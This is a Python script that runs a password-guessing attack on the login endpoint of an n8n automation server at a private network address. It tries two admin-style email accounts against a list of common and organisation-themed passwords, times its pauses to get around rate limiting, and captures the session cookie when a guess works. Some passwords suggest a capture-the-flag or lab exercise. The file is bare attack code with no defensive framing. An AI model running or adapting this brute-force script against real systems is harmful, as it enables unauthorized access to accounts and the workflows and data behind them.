import json,urllib.request as u,time
B="http://10.8.0.100:5678"
def login(email,pw):
    body=json.dumps({"emailOrLdapLoginId":email,"password":pw}).encode()
    req=u.Request(B+"/rest/login",data=body,headers={"Content-Type":"application/json","browser-id":"m"},method="POST")
    try:
        r=u.urlopen(req,timeout=10); ck=r.headers.get('set-cookie','')
        return (200,'AUTH',ck) if 'n8n-auth' in ck else (r.status,'ok','')
    except u.HTTPError as e:
        ck=e.headers.get('set-cookie','')
        if 'n8n-auth' in ck: return (e.code,'AUTH',ck)
        try: m=json.loads(e.read().decode()).get('message','')[:25]
        except: m='?'
        return (e.code,m,'')
    except Exception as ex: return ('ERR',str(ex)[:25],'')
emails=["admin@beemed.com","beemed@beemed.com"]
pws=["Beemed123","BeeMed123","BeeMed2025","BeeMed2024","Beemed@123","Beemed@2025","Pharmacy123","Honeybee123",
 "Honey1234","Beehive123","Password123","Password1","Password12","Admin1234","Admin@123","Admin2025","Changeme123",
 "Welcome123","Welcome1","Letmein123","Qwerty123","Test1234","Secret123","Default123","Hackshield123","HackShield2026",
 "Secdojo123","SecDojo2026","Flag12345","Ctf123456","N8nadmin1","Automate123","Workflow123","Michaeljackson1",
 "Iloveyou1","Sunshine1","Abcd1234","Admin123!","Beemed2025!","P@ssw0rd1","Changeme1","Welcome2025","Beemed1234",
 "Adminbeemed1","Beemedadmin1","Russia2026","Moscow2026"]
hit=None
cnt=0
for pw in pws:
    for em in emails:
        st,msg,ck=login(em,pw)
        print(f"[{st}] {em} / {pw}  {msg}",flush=True)
        if msg=='AUTH':
            print("*** SUCCESS ***",em,pw,ck[:80],flush=True); hit=(em,pw,ck); break
        cnt+=1
        if st==429 or cnt%4==0:
            time.sleep(62)
    if hit: break
print("DONE", hit[:2] if hit else "no success")
